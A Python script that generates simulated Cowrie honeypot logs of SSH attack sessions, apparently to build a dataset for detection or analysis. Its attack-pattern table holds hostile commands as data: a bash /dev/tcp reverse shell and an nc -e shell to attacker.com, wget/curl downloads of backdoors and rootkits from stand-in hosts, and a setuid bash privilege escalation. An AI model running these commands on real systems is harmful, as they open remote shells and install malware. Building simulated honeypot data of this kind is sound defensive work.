#!/usr/bin/env python3
"""Generate diverse attack sessions in Cowrie JSON format for larger dataset."""

import argparse
import json
import os
import random
from datetime import datetime, timedelta, timezone
from uuid import uuid4

DATA_DIR = os.path.join(os.path.dirname(__file__), 'data')
DEFAULT_OUTPUT = os.path.join(DATA_DIR, 'cowrie_simulated.json')
DEFAULT_APPEND_FILE = os.path.join(DATA_DIR, 'cowrie.json')

# Diverse attack patterns
ATTACK_PATTERNS = {
    'brute_force': {
        'commands': ['whoami', 'pwd', 'ls -la', 'cat /etc/passwd', 'wget http://malware.com/file.sh', 'chmod +x file.sh', './file.sh', 'exit'],
        'event_count': 14
    },
    'recon_only': {
        'commands': ['whoami', 'pwd', 'ls -la', 'cat /etc/passwd', 'find / -name "*.conf" 2>/dev/null', 'ps aux', 'netstat -tuln', 'exit'],
        'event_count': 9
    },
    'malware_download': {
        'commands': ['wget http://malicious-site.com/backdoor.py', 'python backdoor.py', 'curl -O http://evil.com/rootkit.tar.gz', 'tar -xzf rootkit.tar.gz', './install.sh', 'exit'],
        'event_count': 7
    },
    'priv_esc_attempt': {
        'commands': ['whoami', 'sudo -l', 'sudo su', 'chmod +s /bin/bash', 'exit'],
        'event_count': 6
    },
    'reverse_shell': {
        'commands': ['bash -i >& /dev/tcp/attacker.com/4444 0>&1', 'nc attacker.com 4444 -e /bin/bash', 'exit'],
        'event_count': 4
    }
}

def generate_random_ip():
    """Generate a random IPv4 address."""
    return '.'.join(str(random.randint(1, 255)) for _ in range(4))

def generate_session(attack_type: str, src_ip: str, base_time: datetime) -> list:
    """Generate a single attack session."""
    session_id = uuid4().hex[:12]
    logs = []

    pattern = ATTACK_PATTERNS.get(attack_type, ATTACK_PATTERNS['brute_force'])

    # Login attempts (common to most attacks)
    if attack_type == 'brute_force':
        # Failed attempts
        passwords = ['123456', 'password', 'admin', 'root', 'toor']
        for i, password in enumerate(passwords, start=1):
            logs.append({
                'eventid': 'cowrie.login.attempt',
                'timestamp': (base_time + timedelta(seconds=i * 5)).isoformat() + 'Z',
                'src_ip': src_ip,
                'session': session_id,
                'command': '',
                'output': '',
                'username': 'root',
                'password': password,
                'success': False,
            })

        # Successful login
        logs.append({
            'eventid': 'cowrie.login.attempt',
            'timestamp': (base_time + timedelta(seconds=35)).isoformat() + 'Z',
            'src_ip': src_ip,
            'session': session_id,
            'command': '',
            'output': '',
            'username': 'root',
            'password': 'toor123',
            'success': True,
        })

        command_start = 35
    else:
        # Direct successful login for other attack types
        logs.append({
            'eventid': 'cowrie.login.attempt',
            'timestamp': base_time.isoformat() + 'Z',
            'src_ip': src_ip,
            'session': session_id,
            'command': '',
            'output': '',
            'username': 'root',
            'password': 'password123',
            'success': True,
        })

        command_start = 0

    # Command execution
    for idx, command in enumerate(pattern['commands'], start=1):
        logs.append({
            'eventid': 'cowrie.command.input',
            'timestamp': (base_time + timedelta(seconds=command_start + idx * 4)).isoformat() + 'Z',
            'src_ip': src_ip,
            'session': session_id,
            'command': command,
            'output': '',
            'username': 'root',
            'password': '',
            'success': False,
        })

    return logs

def generate_multiple_sessions(num_sessions: int = 50) -> list:
    """Generate multiple diverse attack sessions."""
    all_logs = []
    base_time = datetime.now(timezone.utc)

    attack_types = list(ATTACK_PATTERNS.keys())

    for i in range(num_sessions):
        # Random attack type with weighted distribution
        weights = [0.4, 0.3, 0.15, 0.1, 0.05]  # More brute force and recon
        attack_type = random.choices(attack_types, weights=weights)[0]

        # Random IP
        src_ip = generate_random_ip()

        # Stagger session times
        session_time = base_time + timedelta(minutes=i * 2)

        session_logs = generate_session(attack_type, src_ip, session_time)
        all_logs.extend(session_logs)

    return all_logs


def write_logs(logs: list, output_path: str):
    os.makedirs(os.path.dirname(output_path), exist_ok=True)
    with open(output_path, 'w', encoding='utf-8') as f:
        for entry in logs:
            f.write(json.dumps(entry) + '\n')
    print(f'Wrote {len(logs)} simulated log entries to {output_path}')


def append_logs(logs: list, append_path: str):
    os.makedirs(os.path.dirname(append_path), exist_ok=True)
    with open(append_path, 'a', encoding='utf-8') as f:
        for entry in logs:
            f.write(json.dumps(entry) + '\n')
    print(f'Appended {len(logs)} simulated log entries to {append_path}')


def parse_args():
    parser = argparse.ArgumentParser(description='Simulate diverse attacks in Cowrie-style logs')
    parser.add_argument('--num-sessions', type=int, default=50, help='Number of sessions to generate')
    parser.add_argument('--output', default=DEFAULT_OUTPUT, help='Output file for generated Cowrie logs')
    parser.add_argument('--append', action='store_true', help='Append generated logs to data/cowrie.json')
    return parser.parse_args()


def main():
    args = parse_args()
    logs = generate_multiple_sessions(args.num_sessions)
    if args.append:
        append_logs(logs, DEFAULT_APPEND_FILE)


if __name__ == '__main__':
    main()
